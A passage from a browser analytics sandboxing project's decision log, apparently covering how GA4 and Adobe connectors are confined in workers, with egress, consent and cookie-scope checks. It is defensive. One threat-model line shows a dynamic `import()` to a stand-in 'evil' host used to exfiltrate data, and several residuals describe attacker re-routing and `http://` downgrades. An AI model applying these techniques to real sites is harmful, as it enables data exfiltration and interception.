`orgId`/body routing-relevance (ADR-0011 frame-critique):** the `core/` control's check surface is the **URL** (host + `configId`); alloy's `orgId` rides in the **body**, so an honest-`configId`-URL + attacker-`orgId`-body request passes **unheld and unalerted**. 013-03 left open whether `orgId` is an *independent* routing/identity vector. **Probe it** — a live re-probe pinning `configId` while varying `orgId` (does Edge route/namespace identity by body `orgId` independently of the datastream?); **if yes**, the ADR-0011 URL-param kill criterion fires for alloy → extend to a **body/header-aware** check (or pin `orgId`) **with its own alert**. Until probed, treat the body-`orgId` re-route as a **known-uncovered, silent** residual, not neutralized. **Second open residual — protocol-blindness (015-02 review):** the `core/` control keys on `.host` (not scheme) and `pinnedDispatchUrl` preserves the chamber's scheme, so an `http://` downgrade to the honest host+tenant PASSES the check (allowed), and an override re-derives over `http://` — forwarding the honest tenant/identity over cleartext. This is **outside config-integrity's host+tenant surface by design** (ADR-0011 §2); transport pinning (require `https`) belongs to the **egress allow-list (ADR-0004)** — resolve there (pin scheme on the host allow-list), not by widening config-integrity. (Also still open: optionally confirm downstream data-landing in the second tenant — needs read access.)
**Resolved — (d) the blanket `eslint-disable` + linting adoption ([spec 021-03](specs/021-mvp4-hardening/slice-03-eslint-scope.md), 2026-08-31):** the 012-01 (d) craft residual assumed a linter already existed (from the AEM/Airbnb-flavoured disable comments); grounding at implementation found **none was ever wired** in this repo. Resolved by **adopting** ESLint (user direction "add the linter now") — flat `eslint.config.js` on `@eslint/js` **recommended**, `npm run lint` + a CI `Lint (eslint)` gate — and **removing** the whole-file `/* eslint-disable */` from `connectors/alloy/alloy-chamber.worker.js` outright (not narrowing it: under `recommended` the stock-Alloy-hosting worker needs **no** disables — only 2 trivial `no-useless-escape` were auto-fixed). The other 012-01 (d) sub-items (dead-man fetch guard, fetch-shim timeout) were resolved earlier (014-01). See [conventions.md § Code style](conventions.md) + [lightweight-decisions 2026-08-31](decisions/lightweight-decisions.md).
**Resolved — protocol-blindness / transport pin ([spec 021-02](specs/021-mvp4-hardening/slice-02-transport-pin.md), 2026-08-31):** grounded first (AC1, superseding the ADR-0004 pointer above): the 016 endpoint-ceiling already HOLDS an `http://` downgrade wherever it is CO-WIRED with config-integrity (`checkEndpointCeiling`'s `origin` comparison includes the scheme) — confirmed by an executable test (`test/wrapped-sdk-host.test.js`'s ceiling-wired case: the downgrade is held by `endpoint-ceiling`, and config-integrity never even runs). But `createWrappedSdkHost` also ships a SUPPORTED, tested configuration where config-integrity runs STANDALONE with no ceiling co-wired (`runConfigIntegrity = configIntegrity && (!endpointCeiling || …)`; the 015-01/015-02 describe blocks and the 016-02 composition suite's own case (f) — "015 standalone, unweakened" — all wire `configIntegrity` with no `endpointCeiling` key) — there the scheme-blindness was a real, uncaught gap, not a hypothetical. **Fix (defense-in-depth, landed IN `core/config-integrity.js` itself — not the ADR-0004 egress allow-list the original 015-02 review pointed at; the grounding found the more targeted, correct location given the ceiling-less path):** `checkConfigIntegrity` now checks the outbound URL's SCHEME against the pin's own expected transport (`pin.pinnedScheme`, defaulting to `https:` — every shipped pin targets a real Adobe/GA host, so this closes the gap for every existing caller with zero wiring changes) and HOLDS on a mismatch (disposition-neutral reason naming the "transport downgrade" — rides an override alert without contradicting it, same discipline as the other reasons); `pinnedDispatchUrl`'s override re-derive now also re-derives the SCHEME to the pin, so a downgrade can't survive a "corrected" re-point either. **Origin-aware, not hardcoded https** (mirrors 014-01's `reconcileForBrokerJar`, which drops Secure/SameSite rather than hardcoding them because a plain http/localhost jar would reject a Secure cookie outright): a caller legitimately pointed at a localhost/http test origin declares its own `pinnedScheme: "http:"` and is not force-upgraded — the rule is scheme MATCH against the pin's expected transport, not "must be https literally". Tests: `test/alloy-config-integrity.test.js` + `test/wrapped-sdk-host.test.js` (standalone http-downgrade held; already-held-by-the-ceiling when co-wired, confirming (b)/(c); override re-derives to https; the honest https path AND a localhost/http `pinnedScheme:"http:"` pin both unaffected).
**Delivered — GA4 chamber confinement + wire-protocol endpoint ceiling ([spec 016-01](specs/016-mvp3-endpoint-ceiling-enforcement/slice-01-ga4-wire-protocol-ceiling.md), 2026-08-30):** the GA4 chamber is now egress-CONFINED (`core/egress-confinement.js`'s `applyEgressConfinement`, relocated from `connectors/alloy/` and extended with an `opts.withholdFetch` mode — GA4's egress is the `ready` postMessage, not a mediated fetch, so `fetch` is WITHHELD, the INVERSE of alloy's `fetchPreserved` invariant) AND a generic, vendor-neutral `core/endpoint-ceiling.js` (origin+pathname ∈ the connector's declared endpoints, else HOLD + a 009-02 `endpoint-ceiling` alert) is wired into `core/airlock.js`'s async worker dispatch seam. **The ordering fix is the load-bearing part:** because the GA4 chamber is a `type:"module"` worker that statically imports its connector, and ES-module evaluation is post-order, confinement could not run from `chamber.worker.js`'s own body/init handler (a compromised connector's top-level `const f = self.fetch` would already have captured the live fetch by then) — it runs instead as `core/confine-ga4-chamber.js`, a side-effecting module imported FIRST, above the connector imports, so by source-order its top-level (and thus confinement) evaluates first. **Three residuals named, not closed, by this slice:** (1) **tenant-in-query re-route** — the ceiling drops the query (by design, ADR-0006 Kill #4), so a compromised chamber posting to the declared GA4 origin+path with an attacker's `measurement_id` is allowed; this is `core/config-integrity.js`'s (spec 015) job and is explicitly **deferred for GA4** (015-01 scoped it to alloy's `configId` only — a GA4 config-integrity pin is unbuilt). (2) **dynamic `import()`** — a `type:"module"` worker's `await import("https://evil/x")` exfiltrates via the specifier fetch itself, a language-level loader primitive no JS shim (confinement included) can withhold; carried from `core/egress-confinement.js`'s spec-012-01 AC5 disclosure, gated by a worker `connect-src` CSP where the host controls response headers, not by this slice. (3) **multi-chamber per-connector attribution** — `EgressRequest` (`contracts/connector.d.ts`) carries no connector/chamber id, so the ceiling's ability to bind "these declared endpoints belong to THIS chamber" holds only in the current single-connector-per-host model; a multi-chamber host would need an attribution channel this slice does not add. **016-02** (alloy: wrapped-SDK endpoint ceiling reconciled with config-integrity) is the sibling slice for the CDP archetype.
**Delivered — alloy wrapped-SDK endpoint ceiling reconciled with config-integrity ([spec 016-02](specs/016-mvp3-endpoint-ceiling-enforcement/slice-02-alloy-wrapped-sdk-floor.md), 2026-08-30):** the 016-01 control (`checkEndpointCeiling`, origin+pathname) is reused at alloy's already-confined wrapped-SDK dispatch seam (`core/wrapped-sdk-host.js`'s `dispatchInterceptedFetch`), reconciled with 015's config-integrity onto non-overlapping axes — the ceiling runs FIRST on every intercepted egress (owns host+path, closing the path-confinement gap config-integrity's host-only check leaves open); config-integrity's tenant check is scoped to run only when there is no ceiling OR the destination host equals its own `pinnedHost` (015's control code stays byte-unchanged; its no-ceiling standalone tests, in `test/wrapped-sdk-host.test.js` and `test/alloy-config-integrity.test.js`, stay green). The single grounded interact origin (`adobedc.demdex.net/ee/v1/interact`) is declared as the enforced FLOOR, and the 012-04 boundary sentinel (`test/alloy-manifest-declaration.test.js`) is flipped from asserting an *absence* of gating to asserting the ceiling's *presence* (undeclared → hold, declared → allow). **Three residuals tracked, not closed:** (1) **multi-tenant-pin model** — admitting a second tenant-keyed declared origin (e.g. a same-`/ee/`-family Edge host) safely needs config-integrity extended from a single `{pinnedHost, tenantKey, pinnedTenant}` to a `host → pinned-tenant` SET, so each declared origin gets its own tenant check instead of being tenant-blind — the composition-seam's named gap, demonstrated + surfaced (never silently opened) via a `config-integrity: unpinned-declared-origin` diagnostic whenever both controls are wired and a dispatch lands on a declared non-`pinnedHost` origin; (2) **chamber-grounded egress probe** — a real-Edge run THROUGH THE CONFINED CHAMBER (not 013-02's real-DOM main-thread reference run) measuring actual origins + paths + which carry a `configId`-equivalent tenant key, which must **precede** expanding alloy's declared endpoint set beyond the single interact floor (ADR-0006 Kill #2 — the server-directed/wildcard criterion this slice deliberately left unresolved); (3) **dynamic host-mediated sync allowlist** — the demdex/AAM server-directed sync URLs the Edge response returns at runtime cannot be enumerated by any static declaration; whether a runtime-updated, host-mediated allowlist (keyed off a trusted Edge-response field) can safely admit them without reopening the ceiling to attacker steering is an open design question, not attempted here. **Spec 016 is now complete** (016-01 GA4 + 016-02 alloy).

### ~~OQ10 — Egress dispatch and delivery model (incl. last-beacon)~~ — RESOLVED 2026-08-26
~~**Deferred:** [ADR-0002](decisions/adr-0002-event-descriptor-cycle-semantics.md) deliberately stops at the worker boundary; the whole egress model is one coupled decision adversarial review showed cannot be settled by argument. It spans **dispatch location** (worker-side eager and off the INP path but needing a two-sender dedup/ack and a consent snapshot, vs orchestrator-side main-thread and capability-mediated but requiring idle-gating), **delivery under interaction-storm load** (idle-gated main-thread dispatch stalls and builds an undeliverable backlog; eager worker dispatch avoids it), the **aggregate 64 KiB keepalive budget** (Chrome 255/9 caps) that limits the end-of-session flush, and the **unload / last-beacon path**. The canonical last beacon — an outbound click or closing pageview generated *within* the unload window — cannot complete an async worker round-trip to be mapped before the page is torn down, so it is absent from the un-sent requests the unload flush dispatches. Rescuing it needs a main-thread **synchronous mapping fast path** for a declared set of unload-critical event types, which cuts against "mapping stays worker-side" and must honor ADR-0003's out-of-chamber minimization. Shared by egress Option B too (it also maps in the worker), so the Option-B fallback does not retire it.~~
**Resolution trigger:** With the risk-retirement spike, which must measure the INP-versus-delivery tension directly (an INP oracle alone is insufficient; a delivery-rate oracle is needed). The delivery-rate oracle must instrument the **drain stage** too, not just worker egress: the idle-gated main→worker drain (frozen in ADR-0002) itself caps delivery under no-idle load — it either drops-oldest before events reach the worker, or fires on its max-latency cap and runs structured-clone serialization during the storm — so worker-side egress cannot rescue events the drain never delivered, and a number measuring only egress would attribute drain-induced loss to the wrong stage. Record in a dedicated egress ADR. Load-bearing for UC-2 analytics correctness.
**Measured (spike 003, 2026-08-26):** the delivery risk is real — a worker-only keepalive egress delivered 155/300 beacons when the page closed before the worker drained (9s of off-thread work), vs 300/300 with a normal settle; main-thread naive/deferred paths delivered 300/300. So the egress model must backstop delivery on the main thread at `visibilitychange`→`hidden`.
**Closed (2026-08-26):** the main-thread synchronous mapping fast path is implemented (`core/egress.js` `createCriticalDispatcher`; `pushCritical()` + the `visibilitychange`/`pagehide` ring-tail flush in `core/airlock.js`) and re-measured (`rig/teardown.mjs`): the enqueued last beacon is lost in the teardown window (0/5) while `pushCritical` delivers it (5/5) and the ring-tail flush delivers the un-drained tail (50/50), with steady-state INP p75 unchanged at 8ms. Unit-tested (`test/egress-fastpath.test.js`, contract-conformant). The decision is recorded in **ADR-0004**, which extends ADR-0002's deferred egress section. One residual facet (in-worker backlog under *extreme* early close) is parked in ADR-0004 Open questions, not part of OQ10's last-beacon scope.
**Resolved by:** [ADR-0004: Egress dispatch and delivery model](decisions/adr-0004-egress-dispatch-delivery.md).

### ~~OQ11 — Event-payload read-boundary governance~~ — RESOLVED 2026-08-30
~~**Deferred:** [ADR-0003](decisions/adr-0003-projection-snapshot-privacy.md) governs the projection-snapshot read channel (default-deny allowlist). The event-payload channel (the connector's primary input) is open and site-defined — UC-2 custom events, `push()` open object, OQ3 emergent schema — so a field-allowlist collapses to a wildcard (= default-allow). It needs a different model: a host-owned **sensitive-field denylist** that strips known-dangerous fields (raw form inputs, declared PII paths) at the boundary outside the connector's chamber, optionally tightened to an allowlist if OQ3 pins a schema.~~
**Resolution trigger:** With the connector interface contract at drive-order step 5; resolve jointly with **OQ3** (schema pin vs emergent). Record via ADR.
**Resolved by:** [ADR-0012: Event-payload read-boundary governance (OQ11)](decisions/adr-0012-payload-governance.md).
**Implemented — [spec 019-01](specs/019-payload-governance/slice-01-payload-denylist.md), 2026-08-31:** a host-owned INPUT-side sensitive-field denylist ([`core/payload-governance.js`](../core/payload-governance.js) `governPayload` — vendor-neutral, import-free, pure) stripped BEFORE the chamber at BOTH governance points in `core/airlock.js` — a single `sendBatch` chokepoint (drain + flushNow) and the shared sync dispatcher (pushCritical + unloadFlush), so a future async consumer cannot silently bypass it. **Non-mutating** (copy-on-write along denied dotted paths — the local event log/projection keep the raw field, machine-proven). A denied field is provably absent from the GA4 MP body at all three crossings (input≈egress: `map.js` spreads `params`). The tiny built-in default (`password`/`ssn`/`cvv`/card-number family) is **ALWAYS-ON** (maintainer decision 2026-08-31 — the footgun population is the unconfigured one; near-no-op for real payloads), extended by a host `payloadDenylist` option (threaded through `adapters/eds/index.js`); back-compat holds in CONTENT (a clean payload is byte- + reference-identical). **Every** case-variant is stripped (`password`+`Password` — a craft-review value-leak fix); a fail-open on a hostile getter is surfaced (error-level diagnostic), not silent; stripped fields emit a redacted 009-02 diagnostic (field NAME only, never the value). Match semantics pinned (bare = top-level, dotted = nested leaf, case-insensitive, exact) — resolving ADR-0012's own match-semantics open question. **Still open (named residuals):** (a) **alloy-INPUT governance** — a deferred SECOND placement binding the same `governPayload` at the separate `core/wrapped-sdk-host.js` input seam (`chamber.postMessage({type:"event"})`), which neither GA4 chokepoint touches — NOT "governed for free" (ADR-0012 §3 annotated with this correction); (b) alloy **ambient in-chamber collection** (read-minimization, not this channel); (c) the **egress-side XDM strip** (ADR-0012 Option B, alloy vendor body, probe-first); (d) an **OQ3 allowlist tightening** (if OQ3 pins a schema, this seam tightens denylist→allowlist); (e) **value-level PII** in a benign-named field (ADR-0003's projection-side value governance); ~~(f) `contracts/connector.d.ts:39-44`'s OQ11 "pass-through for MVP1 only" comment is now stale for GA4.~~ **RESOLVED (spec 037-01, 2026-09-05):** the `AirlockEvent.payload` docstring is reworded present-tense as part of the 1.0 API pin's frozen-file read-through — OQ11 is cited as resolved (ADR-0012 / spec 019-01), and only the genuinely-open OQ3 payload-SHAPE carve-out remains as a "NOT FROZEN at 1.0" note (`contracts/connector.d.ts`).

### OQ12 — `push()`-surface contract completion — RESOLVED (items 1–3 + `workFactor` 2026-08-27 via 004-04; item 4 2026-08-31 via 021-01) — COMPLETE
**Deferred (original):** Slice 004-02's reviews surfaced four small contract/robustness items around the now-reconciled `push()` surface, none blocking that slice: (1) **`pushCritical`'s caller-facing shape is pinned in no contract doc** — it shares `push()`'s `{ event, ...params }` shape by design (implemented + tested), and the **`push()`-XOR-`pushCritical` caller rule** (ADR-0004: violation silently double-counts) is likewise unpinned; both belong in `contracts/push-api.md`. (2) **Malformed-push behavior** (missing/empty/non-string `event` → drop + `console.warn`, never throw — mirrors `push-event.schema.json`) is a runtime-side clarification the contract doc is silent on. (3) **`getState()` returns the live projection by reference** (contract-consistent per its 🟡 not-a-deep-clone row) — the write-through hazard deserves one contract sentence. (4) **Dispose / idempotent-boot guard**: `createAirlock` registers global unload listeners with no teardown and `bootEdsAnalytics` overwrites `window.airlock`; once-per-page on EDS so accepted, but a library distribution needs a guard. Also: prune the spike's `workFactor` knob from the adapter options, and `pushCritical` bypasses the event log/projection (sent-but-unrecorded; couples to ADR-0004's parked idempotency guard, which wants a descriptor the fast path never creates).
**Resolved (slice 004-04, 2026-08-27):** items **1–3** pinned into [contracts/push-api.md](../contracts/push-api.md) — a `pushCritical()` subsection (its `{event,...params}` shape, synchronous, fire-and-forget keepalive, bypasses the log+projection, the aggregate-keepalive-budget drop behavior) + Supported-table row; the **push()-XOR-`pushCritical`** caller-rule callout; the `getState()`-returns-live-projection-by-reference note; and the malformed-push behavior is covered. The spike's **`workFactor`** knob is **pruned** from `adapters/eds/index.js` (arch review 004-04; the rigs that need it call `createAirlock` directly).
**Resolved — item 4 ([spec 021-01](specs/021-mvp4-hardening/slice-01-dispose-idempotent-boot.md), 2026-08-31):** `createAirlock`'s returned handle gains **`dispose()`** — the `visibilitychange`/`pagehide` listeners now carry NAMED references (not anonymous inline fns) so `dispose()` can `removeEventListener` them, and it calls `worker.terminate()`. Idempotent (a `disposed` guard makes a second call a no-op) and null-safe (no `addEventListener`/`removeEventListener` global, or a Worker with no `.terminate`, both silently skip rather than throw). `adapters/eds/index.js`'s `bootEdsAnalytics` is now **idempotent**: a second boot on a page that already has `window.airlock` disposes the prior instance first (`window.airlock.dispose()`) before installing the new one — dispose-prior-then-reboot, never a stacked second Worker + second unload-listener set. The single-boot path is byte-unchanged (additive only). **OQ12 is now fully resolved** (items 1–4 + `workFactor` all closed). The `pushCritical` log/projection bypass / ADR-0004 parked idempotency guard noted alongside the original item 4 remains a SEPARATE, still-open concern (not part of this dispose/re-boot guard) — not tracked under any open OQ number here; worth a fresh entry if it becomes actionable.

### OQ13 — Identity-cookie follow-ups (post-004-03 review residue) — item 1 RESOLVED 2026-08-30 (017-02); item 2 RESOLVED 2026-09-08 (039-03); item 4 RESOLVED 2026-09-05 (035-01) for the live grant; item 5 RESOLVED 2026-09-11 (043-01); item 3 open
**Deferred (original):** Slice 004-03 shipped host-side GA4 identity sourcing (`_ga` parse; GA1-format generate+persist; per-page session fallback) and its reviews parked five follow-ups, none blocking that slice: (1) **Consent-gating the identity-cookie write** — the seal gates egress only (AD-9); the first-party `_ga` write is consent-ungated in MVP1 (fine on the consent-free testbed; a privacy-positioned deployment wants the write behind consent state too). (2) **Session-cookie persistence** — on a gtag-free site nothing writes `_ga_<stream>`, so an MPA mints a fresh session per page; deciding whether/what airlock persists for sessions is deliberately NOT in 004-03. (3) **Multi-stream `_ga_*` selection policy** — current policy is first-in-jar-order wins (documented in `connectors/ga4/cookies.js`); also open: whether the capability shape grows a `list()` for chamber-side discovery or discovery stays a host duty feeding ctx. (4) **Name-scoped cookie grant wrapper** — `adapters/eds/cookies.js` is the RAW whole-jar host backing (JSDoc caveat added); before any connector grant it needs a default-deny name-scope wrapper per `CapabilityRequest.cookies`, with the cookie **name validated** on `set` (attribute-injection surface), and its likely eventual home is `core/` per capability.d.ts's "backed by the orchestrator". Two accepted behaviors ride with this item: a `SecurityError` in cookie-blocked/sandboxed contexts currently degrades to a **visible boot failure** (`__airlockBootFailed`) rather than a null-identity boot — revisit toward graceful null-identity when the wrapper lands; and whether the init-time identity ctx eventually folds into the **ADR-0003 declaration mechanism** (a manifest declaring `clientId`/`sessionId` needs) or stays host-composed. (5) **Pair-scan loop duplication** (adapter accessor vs connector parser) — rule-of-three: extract on a third copy.
**Resolved (slice [017-02](specs/017-mvp3-purpose-vector-consent/slice-02-storage-deny.md), 2026-08-30):** item **1** — the identity **READ+WRITE** (not just the write; the frame-critique's load-bearing correction) now gates on `analytics_storage` (ADR-0007 point ②). `sourceGa4Ctx` (`connectors/ga4/cookies.js`) takes a `storageGranted` opt, threaded from `adapters/eds/index.js` (`consent ? resolveConsent(consent, "analytics_storage") === "granted" : true`). Not granted (denied OR pending) -> mint a **fresh ephemeral** `client_id` unconditionally, **never reading** an existing persisted `_ga` (reading-and-using it would itself be using denied storage — the leak a write-only gate would have shipped, closed here) — and force `session_id` to the per-page fallback, never reading `_ga_<stream>`. **Back-compat preserved:** `storageGranted` defaults `true`, so a caller with no consent vector wired at all (or an explicit `"granted"`) keeps 004-03's byte-identical always-persist flow. Tested (`test/ga4-cookies.test.js`), incl. the pre-existing-`_ga` leak case asserting the jar's `get` is never even called.

**Resolved (slice [039-03](specs/039-ga4-gtag-connector/slice-03-session-state-writer.md), 2026-09-08):** item **2** (OQ13-2, session-cookie persistence) — ~~on a gtag-free site nothing writes `_ga_<stream>`, so an MPA mints a fresh session per page~~. `writeGa4SessionState` (`connectors/ga4/cookies.js`, host-called, `analytics_storage`-gated, reusing the 017-02 seam) is now the `_ga_<stream>` read-modify-write session writer, reproducing gtag's GS2 state machine (first-visit / same-session continuation / >timeout new session; `timeout = config.sessionTimeoutMinutes`, default 30) live-observed 2026-09-08. Sessions persist across an MPA (`sid`/`sct` reused within a session), verified field-for-field against `test/fixtures/parity-ga4-collect-multipage.redacted.json`. **Deferred to the host-wiring slice:** no production caller invokes `writeGa4SessionState` yet — the host must override `ctx.sessionId` with the writer's return and derive `streamCookieName` from the measurement id (see 039-03's deviation log).
**Resolved (slice [035-01](specs/035-cookie-grant-wrapper/slice-01-name-scoped-wrapper.md), 2026-09-05) — item 4, for the ONE live connector cookie grant (alloy's):** the frame-critique RETARGETED item 4 off `adapters/eds/cookies.js` (`createCookieCapability`) — verified HOST-side-only, granted to NO connector (its docstring: "no connector grant flow is exercised yet") — onto the real live alloy grant seams. Landed default-deny name-scope + name-validation on BOTH halves, enforced host-side on the trusted seam (034-01 — never trusting the untrusted chamber to scope itself): (a) READ — `scopeSeedCookies` (`core/cookie-scope.js`) filters the boot seed to alloy's declared names BEFORE `host.init`, closing the live whole-jar READ leak (a chamber granted `kndctr_`/`AMCV_`/`demdex` can no longer read `_ga`/session/auth cookies); (b) WRITE — the `cookie-writeback` handler (`core/wrapped-sdk-host.js`) validates the name (RFC 6265 token — `isValidCookieName`) + scopes it (`matchesGrantedName`, exact-vs-prefix) before `caps.cookies.reconcile`, dropping+diagnosing (`kind:"cookie-scope"`, name-only redaction) an invalid/un-granted name. One SSOT: `ALLOY_COOKIE_NAMES` (`connectors/alloy/connector.js`) feeds both seams. Opt-in (`grantedCookieNames` null ⇒ byte-identical to pre-035-01). The exact-vs-prefix semantic is now documented at the `CapabilityRequest.cookies` declaration site (`contracts/capability.d.ts`). **Carried follow-ons (named, NOT closed):** (i) the `{get,set}` name-scoping wrapper for `createCookieCapability` itself — still the raw whole-jar host accessor, but granted to no connector, so hardened if/when one is; (ii) the `SecurityError`→graceful-null-identity rider (still degrades to the visible `__airlockBootFailed`); ~~(iii) **arch #1 (035-01, → 037 1.0 pin) fail-open-by-omission** — a FUTURE connector wiring `caps.cookies.reconcile` but omitting `grantedCookieNames` silently reverts to unscoped/unvalidated writes; couple the reconcile-sink to a required scope set (or pin the coupling) at the 1.0 surface freeze.~~ **RULED (spec 037-01, [ADR-0017](decisions/adr-0017-airlock-1-0-api-contract.md)):** `cookies.reconcile` stays HOST-INTERNAL and is explicitly **NOT FROZEN at 1.0** — no coupling is pinned into the frozen contract (pinning it would itself be a stability commitment on what is deliberately an internal sink, not a connector-facing grant). The fail-open-by-omission risk is named directly in `capability.d.ts`'s `reconcile` docstring as a named, unpinned integrator risk, not closed by a shipped guarantee; (iv) **arch #2 (035-01) value-side residual** — the scope is NAME-only; the cookie VALUE + non-stripped attributes (`path`/`expires`/`max-age`) are unvalidated on the reconcile path (`reconcileForBrokerJar` drops only domain/secure/samesite; browsers reject control chars in `document.cookie`), incl. the Overview-item-2 "newline in value" case — a candidate hardening follow-on.
**Resolved (slice [043-01](specs/043-cookie-pair-scan-accessor/slice-01-extract-getcookievalue.md), 2026-09-11) — item 5:** the pair-scan loop duplication is retired. 026-04 added the third byte-identical "read a cookie value by exact name" copy (`adapters/eds/index.js`'s `readCookieValue`), tripping the [extract-on-third-caller convention](conventions.md)'s rule of three. Extracted the shared exact-name accessor `getCookieValue(cookieString, name)` into the pure, import-free leaf `core/cookie-parse.js` (mirrors `core/cookie-scope.js`'s leaf shape) and repointed both exact-name copies (`readCookieValue` — now deleted — and `adapters/eds/cookies.js`'s mediated `get(name)` inner loop, reconciled to its `Promise<string|null>` contract via `?? null`). Behavior-preserving (full `npx vitest run` green, 101 files / 1548 tests; new `test/cookie-parse.test.js` witnesses the edges; no `readCookieValue` code references remain). The prefix-match (`findGaStreamCookie`) / first-pair / filter / scoping **variants stay open-coded** — genuinely different accessors, not lazy non-extractions (spec 043 §A2); no generic pair-iterator introduced (leanness).
**Still open — item 3:** (2 RESOLVED — 039-03, the `_ga_<stream>` session writer; see the Resolved note above.) (3) **Multi-stream `_ga_*` selection policy** — current policy is first-in-jar-order wins (documented in `connectors/ga4/cookies.js`); also open: whether the capability shape grows a `list()` for chamber-side discovery or discovery stays a host duty feeding ctx. (4) **Name-scoped cookie grant wrapper** — RESOLVED for the live grant (035-01, above); its carried follow-ons (the `createCookieCapability` `{get,set}` wrapper, the `SecurityError`→null-identity rider, the fail-open-by-omission coupling for the 1.0 pin, and the value-side reconcile-path residual) are listed there. ~~(5) **Pair-scan loop duplication** (adapter accessor vs connector parser) — rule-of-three: extract on a third copy.~~ **RESOLVED — 043-01 (see the Resolved note above).**
**Resolution trigger:** (2) DONE (039-03 — the `_ga_<stream>` writer; see the Resolved note above). (3) with the first connector-requested cookie grant (OQ9/MVP2 capability work). (4) DONE (035-01); its follow-on (iii) was ruled by 037-01 (see item 4 above). (5) DONE (043-01).

### OQ13-b — the `_gcl_au` linker-cookie writer on a rewired page (named MVP8; resolves MVP9 — from the 044-01 frame-critique)
**Named 2026-09-11 (spec [044-01](specs/044-google-ads-connector/slice-01-core-aw-beacon.md) frame-critique).** `_gcl_au`
(the Google Ads first-party linker id → the `auid` beacon param) is written by the **conversion-linker runtime** — the
container tag airlock replaces (repo-wide: **zero** `_gcl_au` writers in airlock). Sourcing it is fine while the
container still runs (R-009 §(c) read it live on `erp.intuit.com`), but on a fully-rewired, container-removed page
nothing writes it, so the Google Ads connector emits **no `auid`**. The strict analogue of **OQ13-2** (`_ga_<stream>`).
044-01's disposition is **read-when-present / omit-when-absent / never-mint** (a fabricated `_gcl_au` is a garbage
remarketing-audience key, unlike an arbitrary `_ga` cid).
**Open:** whether airlock should ever *write*/derive `_gcl_au` (and whether a minted remarketing key is valid at all),
or whether remarketing-audience continuity across container removal is intrinsically an MVP9 live-rewire concern (needing
the container's own linker during a transition, or the E10 credentialed path).
**Resolution trigger:** the MVP9 live rewire (does `auid` need to survive container removal for remarketing parity?), or
an owner ruling that a minted/derived linker id is never valid.

## Architecture — resolved at vision level (2026-08-25)

> These were wizard-deferred "no signal" items; the seeded design docs now carry the signal. Vision-level direction is set; implementation-level specifics (version pins, exact interfaces) still land with the first code spec + an ADR.

### Decision: Tech stack — RESOLVED (vision level)
**Was deferred:** No signal from the initial pitch about runtime, language, framework, or platform.
**Now:** product-vision § Stack + architecture § Tech stack specify vanilla **ES modules** (no runtime framework), **Web Workers** (batched `postMessage`, structured clone; deliberately no SharedArrayBuffer / COOP-COEP), egress via `fetch(url, { keepalive: true })`, `PerformanceObserver` for diagnostics, **vitest** for tests, **GA4 Measurement Protocol** as the external validatable contract. Reuses `ramboz/aem-cwv-helper` primitives.
**Remaining:** version pins and lint/build config — set by the first code spec (see Conventions below).

### Decision: Module boundaries — RESOLVED (vision level)
**Was deferred:** No modules yet — boundaries become explicit when the first contract is defined.
**Now:** architecture § Module boundaries + § Repository structure define the capture layer / orchestrator / worker runtime / airlock capability bridge / two seams, and the `core/` `adapters/eds/` `connectors/*` `diagnostics/` `test/` layout.
**Remaining:** formal interface contracts (connector interface, capability API, seam drivers) — pin via `/jig:contracts` before implementation (drive-order step 5).

## Conventions

### ~~Decision: Code style and linting~~ — RESOLVED 2026-08-31 (spec 021-03)
~~**Deferred:** No signal from the initial pitch. (Still open.)~~
**Resolution trigger:** First spec that produces non-trivial code, or first time inconsistency causes friction.
**Resolved (spec 021-03, user direction "add the linter now"):** ESLint 10 flat config
(`eslint.config.js`) on the `@eslint/js` **recommended** baseline; `npm run lint` + a CI `Lint (eslint)`
step gate on it. Per-env globals by glob (browser / worker / node / vitest); `probes/` + `rig/out/` ignored;
whole-file `/* eslint-disable */` disallowed (the `alloy-chamber.worker.js` blanket was removed, not narrowed —
under `recommended` the file needs no disables). `recommended` chosen over AEM/Airbnb deliberately (real-bug
ruleset, no style-cleanup avalanche); the stricter ruleset stays a deferred option. See
[conventions.md § Code style](conventions.md) + [lightweight-decisions.md](decisions/lightweight-decisions.md).

### Decision: Testing framework — RESOLVED (vitest)
**Was deferred:** No signal from the initial pitch.
**Now:** **vitest**, per product-vision § Stack and architecture § Tech stack. Servo-scored oracle components live under `test/`.
**Landed (spec 007):** vitest config (`vitest.config.js` + `vitest.oracle.config.js`) and the oracle components. Per [ADR-0005](decisions/adr-0005-oracle-design.md), the three are **not** all `oracle.sh` `COMPONENTS` entries: only **`ga4_mp_conformance`** is a hermetic servo-unattended gating component (`oracle.sh`); **`isolation_invariant`** is a real-Worker browser-CI rig (`npm run rig:isolation`, gates the CI job, not the composite); **`cwv_budget`** is a jig-supervised **advisory** invocation (`npm run cwv:budget`, never in `COMPONENTS`). Do not add `cwv_budget`/`isolation_invariant` to the gating array.

## Seal bypasses (SB-n)

A seal bypass is a deliberate, recorded weakening of a seal (consent, endpoint ceiling, cookie scope, payload governance, sanitizer, chamber confinement). Code that takes one calls `sealBypass()` from `core/seal-bypass.js`, which warns once per page per code, and adds a row here plus the known-gap text in the disclosures of the slice that adds it. `test/seal-bypass-registry.test.js` fails if a call site has no row or a row has no call site (spec 072-08 S0). Columns: id, code, seal, location, known gap, follow-up and resolution trigger, approving ADR or owner decision.

| ID | Code | Seal | Location | Known gap | Follow-up (trigger) | Approved by |
|---|---|---|---|---|---|---|

None today. The four candidates in the worker-move arch pass (SB-1 pump trusts the hub, SB-2 raw cookie jar to the hub, SB-3 interact before consent, SB-4 hub-direct egress) were rejected and are not registered. RUM/OpTel's ungated path is a recorded decision (`lightweight-decisions.md`), not an SB entry (owner decision, 2026-12-19).

## Operations

### ~~Decision: CI/CD setup~~ — RESOLVED 2026-08-27 (spec 007)
~~**Deferred:** No CI configured (scaffolded with `--no-ci`).~~
**Resolution trigger:** First spec that crosses a deploy boundary; also required before servo unattended loops can run the GA4 conformance oracle in CI (drive-order step 9, GA4 route).
**Resolved (spec 007-04 + 007-05):** `.github/workflows/ci.yml` runs two jobs on
every push/PR, credential-free (no secrets), routed per
[ADR-0005](decisions/adr-0005-oracle-design.md):
- **`hermetic-oracle`** (07-04): `npm ci` + `npm test` + `npm run test:oracle`
  (the `ga4_mp_conformance` gate-flip proof) + the `contracts` validator — the
  fast, browser-free hermetic gate.
- **`browser-oracle`** (07-05): installs Playwright/chromium; **gates** on
  `rig:isolation` (07-02) + `rig:uc1` (flicker); runs `cwv_budget` **advisory**
  (`continue-on-error`); uploads the CWV scoreboard + OQ6 challenger screenshot
  as artifacts. A separate job, so a chromium-install failure never blocks the
  hermetic gate.
**Caveat:** verified **offline** — YAML valid, all step commands green locally,
seeded-regression demos red→restored, `act -n` reached Docker-not-running. **A
